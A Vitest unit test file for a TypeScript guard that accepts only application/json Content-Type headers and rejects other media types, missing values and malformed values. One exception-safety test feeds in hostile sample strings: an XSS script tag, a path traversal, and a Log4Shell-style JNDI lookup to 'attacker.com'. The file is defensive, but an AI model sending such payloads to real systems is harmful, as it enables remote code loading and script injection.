import { describe, expect, it } from 'vitest';

import { isErr, isOk, ValidationError } from '@krona/core';

import { requireJsonContentType } from '../src/content-type.js';

describe('requireJsonContentType guard unit tests (API-7)', () => {
  describe('Surface signature and Result contract', () => {
    it('is exported as a function', () => {
      expect(typeof requireJsonContentType).toBe('function');
    });

    it('returns a Result object with ok boolean property', () => {
      const validResult = requireJsonContentType('application/json');
      expect(typeof validResult).toBe('object');
      expect(validResult).not.toBeNull();
      expect('ok' in validResult).toBe(true);
      expect(typeof validResult.ok).toBe('boolean');

      const invalidResult = requireJsonContentType('text/plain');
      expect(typeof invalidResult).toBe('object');
      expect(invalidResult).not.toBeNull();
      expect('ok' in invalidResult).toBe(true);
      expect(typeof invalidResult.ok).toBe('boolean');
    });
  });

  describe('Requirement 1: Valid application/json media types', () => {
    it('accepts exact application/json', () => {
      const result = requireJsonContentType('application/json');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toBeUndefined();
      }
    });

    it('accepts application/json regardless of case', () => {
      const variants = [
        'APPLICATION/JSON',
        'Application/Json',
        'application/JSON',
        'APPLICATION/json',
        'aPpLiCaTiOn/JsOn',
      ];

      for (const variant of variants) {
        const result = requireJsonContentType(variant);
        expect(isOk(result), `expected "${variant}" to be accepted`).toBe(true);
      }
    });

    it('accepts application/json with parameters such as charset', () => {
      const withParams = [
        'application/json; charset=utf-8',
        'application/json;charset=utf-8',
        'application/json; charset=UTF-8',
        'application/json;charset=UTF-8',
        'application/json; charset="utf-8"',
        'APPLICATION/JSON; CHARSET=UTF-8',
        'application/json; charset=utf-8; version=1',
        'application/json; boundary=something',
        'application/json; profile="https://example.com/schema"',
      ];

      for (const header of withParams) {
        const result = requireJsonContentType(header);
        expect(isOk(result), `expected "${header}" to be accepted`).toBe(true);
      }
    });

    it('accepts application/json with leading and trailing whitespace', () => {
      const withWhitespace = [
        '  application/json',
        'application/json  ',
        '  application/json  ',
        '\tapplication/json\n',
        '  application/json; charset=utf-8  ',
        'application/json ; charset=utf-8',
        '  application/json ; charset=UTF-8  ',
      ];

      for (const header of withWhitespace) {
        const result = requireJsonContentType(header);
        expect(isOk(result), `expected "${header}" with whitespace to be accepted`).toBe(true);
      }
    });
  });

  describe('Requirement 2: Rejection of other media types with ValidationError (415 signal)', () => {
    it('rejects text/plain with ValidationError', () => {
      const result = requireJsonContentType('text/plain');
      expect(isErr(result)).toBe(true);
      if (!result.ok) {
        expect(result.error).toBeInstanceOf(ValidationError);
        expect(result.error.code).toBe('VALIDATION_ERROR');
      }
    });

    it('rejects application/xml with ValidationError', () => {
      const result = requireJsonContentType('application/xml');
      expect(isErr(result)).toBe(true);
      if (!result.ok) {
        expect(result.error).toBeInstanceOf(ValidationError);
        expect(result.error.code).toBe('VALIDATION_ERROR');
      }
    });

    it('rejects multipart/form-data with ValidationError', () => {
      const result = requireJsonContentType('multipart/form-data; boundary=something');
      expect(isErr(result)).toBe(true);
      if (!result.ok) {
        expect(result.error).toBeInstanceOf(ValidationError);
        expect(result.error.code).toBe('VALIDATION_ERROR');
      }
    });

    it('rejects common non-JSON media types', () => {
      const rejectedTypes = [
        'application/x-www-form-urlencoded',
        'text/html',
        'text/xml',
        'text/json',
        'application/octet-stream',
        'application/javascript',
        'application/pdf',
        'image/png',
        'image/jpeg',
        'text/plain; charset=utf-8',
        'application/xml; charset=utf-8',
      ];

      for (const header of rejectedTypes) {
        const result = requireJsonContentType(header);
        expect(isErr(result), `expected "${header}" to be rejected with ValidationError`).toBe(true);
        if (!result.ok) {
          expect(result.error).toBeInstanceOf(ValidationError);
          expect(result.error.code).toBe('VALIDATION_ERROR');
        }
      }
    });

    it('provides an error detail/reason indicating unsupported media type for 415 response', () => {
      const result = requireJsonContentType('application/xml');
      expect(isErr(result)).toBe(true);
      if (!result.ok) {
        expect(result.error).toBeInstanceOf(ValidationError);
        const details = result.error.details as Record<string, unknown> | undefined;
        const hasUnsupportedSignal =
          details?.reason === 'unsupported_media_type' ||
          details?.statusCode === 415 ||
          details?.status === 415 ||
          details?.field === 'content-type' ||
          (typeof result.error.message === 'string' &&
            /unsupported|media.type|415|content.type/i.test(result.error.message));
        expect(hasUnsupportedSignal, 'expected ValidationError to provide 415 or unsupported media type signal').toBe(true);
      }
    });
  });

  describe('Requirement 3: Missing or empty header rejection (415 signal)', () => {
    it('rejects undefined header with ValidationError', () => {
      const result = requireJsonContentType(undefined);
      expect(isErr(result)).toBe(true);
      if (!result.ok) {
        expect(result.error).toBeInstanceOf(ValidationError);
        expect(result.error.code).toBe('VALIDATION_ERROR');
      }
    });

    it('rejects empty string header with ValidationError', () => {
      const result = requireJsonContentType('');
      expect(isErr(result)).toBe(true);
      if (!result.ok) {
        expect(result.error).toBeInstanceOf(ValidationError);
        expect(result.error.code).toBe('VALIDATION_ERROR');
      }
    });

    it('rejects whitespace-only header with ValidationError', () => {
      const whitespaces = [' ', '   ', '\t', '\n', '\r\n', '  \t  \n  '];
      for (const ws of whitespaces) {
        const result = requireJsonContentType(ws);
        expect(isErr(result), `expected whitespace-only "${JSON.stringify(ws)}" to be rejected`).toBe(true);
        if (!result.ok) {
          expect(result.error).toBeInstanceOf(ValidationError);
          expect(result.error.code).toBe('VALIDATION_ERROR');
        }
      }
    });
  });

  describe('Requirement 4: Whitespace trimming and garbage/malformed input', () => {
    it('rejects incomplete MIME type "json" without type prefix', () => {
      const result = requireJsonContentType('json');
      expect(isErr(result)).toBe(true);
      if (!result.ok) {
        expect(result.error).toBeInstanceOf(ValidationError);
      }
    });

    it('rejects incomplete MIME type "application/" without subtype', () => {
      const result = requireJsonContentType('application/');
      expect(isErr(result)).toBe(true);
      if (!result.ok) {
        expect(result.error).toBeInstanceOf(ValidationError);
      }
    });

    it('rejects garbage and malformed header values', () => {
      const garbageHeaders = [
        '/json',
        '/',
        'application',
        'not-a-content-type',
        'application/json/extra',
        'application/json extra',
        '; charset=utf-8',
        ',',
        '???',
        'application / json',
      ];

      for (const garbage of garbageHeaders) {
        const result = requireJsonContentType(garbage);
        expect(isErr(result), `expected garbage "${garbage}" to be rejected with ValidationError`).toBe(true);
        if (!result.ok) {
          expect(result.error).toBeInstanceOf(ValidationError);
        }
      }
    });
  });

  describe('Requirement 5: Exception safety and pure function contract (no throw)', () => {
    it('never throws exceptions on arbitrary or malicious strings', () => {
      const exoticInputs = [
        undefined,
        '',
        '   ',
        'application/json\0',
        'application/json; invalid=;;;;',
        'application/' + 'x'.repeat(1000),
        'application/json; param=' + 'y'.repeat(5000),
        '<script>alert("xss")</script>',
        '${jndi:ldap://attacker.com/a}',
        '../foo/bar',
      ];

      for (const input of exoticInputs) {
        expect(() => requireJsonContentType(input)).not.toThrow();
      }
    });

    it('behaves idempotently and purely across multiple invocations', () => {
      const inputs = [
        'application/json',
        'text/plain',
        undefined,
        'application/json; charset=utf-8',
        'invalid',
      ];

      for (const input of inputs) {
        const first = requireJsonContentType(input);
        const second = requireJsonContentType(input);

        expect(first.ok).toBe(second.ok);
        if (first.ok && second.ok) {
          expect(first.value).toBe(second.value);
        } else if (!first.ok && !second.ok) {
          expect(first.error.code).toBe(second.error.code);
        }
      }
    });
  });
});
